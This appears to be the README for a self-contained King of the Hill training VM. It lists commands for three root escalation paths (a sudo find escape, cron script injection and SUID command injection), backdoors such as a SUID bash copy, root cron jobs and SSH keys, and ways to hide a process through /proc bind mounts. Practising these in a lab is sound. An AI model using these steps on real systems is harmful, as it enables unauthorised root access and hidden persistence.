# King of the Hill — Linux Terminal Tactics Lab

A single-VM KoTH sandbox where you fight six autonomous bots for control of `/root/king.txt`.
The goal is to get root, claim the file, and **keep it** while bots actively work against you.
Designed for ~30 minutes of play. Does not require CML.

## What gets created

- `koth-hill`: Ubuntu 22.04 VM with three independent privesc paths, six bot users running as
  systemd services, a SQLite scoring system, and a live web dashboard.

## What the lab teaches

- Session enumeration: `who`, `w`, `ps`, `/proc` inspection
- Session eviction: `pkill -t pts/X`, `tmux` hijacking
- Privilege escalation: `sudo` misconfig, SUID injection, world-writable cron scripts
- Persistence: crontab, `/etc/bash.bashrc` hooks, `tmux` sessions, SSH keys
- Defense: `chattr +i`, `inotifywait`, `/proc` bind-mount hiding
- Situational awareness: reading bot intel logs, detecting PATH hijacks

## Quick start

```bash
cd koth-linux-lab
vagrant up --provider=vmware_desktop   # or virtualbox
ssh player@localhost -p 2222           # password: letmein
cat README.txt
```

Scoreboard auto-refreshes at `http://localhost:8080`.

## Tuning difficulty

Edit the top of `Vagrantfile` before `vagrant up`:

```ruby
bot_speed:    "easy",     # easy | normal | hard
enabled_bots: %w[daemon sentry],   # remove bots to reduce pressure
```

`easy` triples all bot sleep intervals and extends the grace period to 3 minutes.
`hard` removes most pauses and starts attacks within 30 seconds.

---

## Command reference

The lab is intentionally playable without prior knowledge of these commands.
Work through them roughly in order — each section unlocks the next.

### 1. Situational awareness

```bash
# Who else is on the box right now?
who
w

# What processes are running and as which user?
ps aux
ps -eo pid,user,tty,comm --no-header | grep pts

# What's the process tree — who spawned what?
ps -ef --forest

# Any network connections? Reverse shells show up here.
ss -tupa
lsof -i -nP

# Are there tmux sessions you can attach to?
tmux ls
```

### 2. Privilege escalation recon

```bash
# What can your user run as root without a password?
sudo -l

# Find SUID binaries — any root-owned ones with the s bit?
find / -perm /4000 -type f 2>/dev/null

# Any cron jobs running as root?
cat /etc/cron.d/*
crontab -l

# World-writable files owned by root — writable cron scripts?
find / -writable -user root -type f 2>/dev/null | grep -v proc

# What's in /opt/lab/?
ls -la /opt/lab/
```

### 3. Getting root

Three independent paths exist. Hints from `sudo -l` and `/opt/lab/`:

```bash
# Path 1 — sudo find escape
sudo find . -exec /bin/bash \; -quit

# Path 2 — inject into the world-writable root cron script, wait 60 s
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /opt/lab/backup.sh
# ... wait one minute ...
/tmp/rootbash -p

# Path 3 — SUID binary command injection (tail -n 5 <arg> passed to system())
/opt/lab/helper "; /bin/bash -p"
```

### 4. Claiming and watching the flag

```bash
# Claim the hill
echo "YourName" > /root/king.txt

# Watch it in real time
watch -n 2 cat /root/king.txt

# Check the scoreboard
# http://localhost:8080
```

### 5. Keeping it — fighting the bots

```bash
# sentry locks the file with chattr. Remove the lock first.
lsattr /root/king.txt          # 'i' flag = immutable
chattr -i /root/king.txt       # remove lock
echo "YourName" > /root/king.txt
chattr +i /root/king.txt       # lock it yourself

# Watch for sentry's inotifywait reclaim — kill it first
ps aux | grep inotify
pkill -f inotifywait

# Find and stop sentry's systemd service (needs root)
systemctl stop bot-sentry
systemctl disable bot-sentry

# Stop all bots at once
for b in ghost daemon watcher chaos sentry lurker; do systemctl stop bot-$b; done
```

### 6. Session spying and eviction

```bash
# Read what the bots have logged about you
cat /tmp/.ghost_intel
cat /tmp/.watcher_intel
cat /tmp/.lurker_intel
cat /var/lib/koth/sentry.log

# Evict a rival session by TTY
who                            # find their pts/X
pkill -9 -t pts/1              # kick them off

# Inject text into another user's terminal (root required)
echo "hello" > /dev/pts/1
```

### 7. Process hiding

```bash
# Hide your shell's /proc entry so pkill can't find it by TTY
mount -o bind /tmp /proc/$$

# Verify it's hidden
ps aux | grep $$               # your PID disappears from ps output
mount | grep proc              # your bind mount is visible here

# A rival who knows to look can unmount it
umount /proc/<their-pid>
```

### 8. Hijacking tmux sessions

```bash
# List all sessions on the box (as root, see all users' sessions)
tmux ls

# Attach to daemon's or sentry's session — gives you their shell and sudo rights
tmux attach -t daemon-persist
tmux attach -t sentry-watch    # sentry has ALL sudo = instant root
```

### 9. Persistence — keeping a foothold

```bash
# Add your SSH key so you can get back in even if kicked out
mkdir -p /root/.ssh
echo "ssh-rsa AAAA...yourkey..." >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys

# Plant a root cron job that rewrites king.txt every minute
echo "* * * * * root echo YourName > /root/king.txt" > /etc/cron.d/myking

# SUID bash backdoor — any user can call it
cp /bin/bash /tmp/.hax
chmod +s /tmp/.hax
/tmp/.hax -p                   # gives you root shell

# Note: sentry sweeps /tmp for SUID bash copies and strips the s bit
```

### 10. Detecting chaos's PATH hijack

```bash
# chaos prepends /tmp/.bin to PATH — fake wrappers log your commands
echo $PATH
ls -la /tmp/.bin/              # see what's being wrapped

# Fix: use absolute paths or remove the hijack
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
# Or as root:
sed -i 's|/tmp/.bin:||' /etc/environment
```

### 11. /proc deep-dive (advanced)

```bash
# See everything a running process has open
ls -la /proc/<pid>/fd          # open file descriptors
cat /proc/<pid>/cmdline | tr '\0' ' '    # full command with args
cat /proc/<pid>/environ | tr '\0' '\n'   # full environment
readlink /proc/<pid>/cwd       # working directory
readlink /proc/<pid>/exe       # executable path
cat /proc/<pid>/maps           # loaded libs — detect LD_PRELOAD hooks
cat /proc/<pid>/net/tcp        # network connections from that process's namespace
```

---

## Bot quick-reference

| Bot | What it does | How to counter |
|-----|-------------|----------------|
| **ghost** | Evicts your TTY (~35% per cycle). Hides via `/proc` bind mount. Logs your every command. | Find its PID via `mount | grep proc`, `umount` it, then `pkill -u ghost` |
| **daemon** | Claims king.txt every 20 s. Cron + bashrc persistence. Uses SUID helper to fight sentry's chattr lock. | `crontab -u daemon -r`; edit `/etc/bash.bashrc`; `systemctl stop bot-daemon` |
| **watcher** | Reads your `/proc/PID/environ`. Sends fake system alerts to your TTY. | Ignore alerts; check `/tmp/.watcher_intel` to see what it knows |
| **chaos** | PATH hijack in `/tmp/.bin/`. Fake `linpeas.sh` that kills your shell. Chmods rival tools to 000. | `cat` every script before running; fix your `$PATH`; check `/tmp/.chaos_victims` |
| **sentry** | Instant reclaim via `inotifywait` + `chattr +i`. `at` job backup. Sweeps SUID backdoors. Tmux `sentry-watch` = root shortcut. | `tmux attach -t sentry-watch` → root shell → `systemctl stop bot-sentry` |
| **lurker** | Dormant, then springs when you're king. 10-second cycle. Sweeps your tools from `/tmp`. | Be fast with persistence after claiming; hide your tools outside `/tmp` |
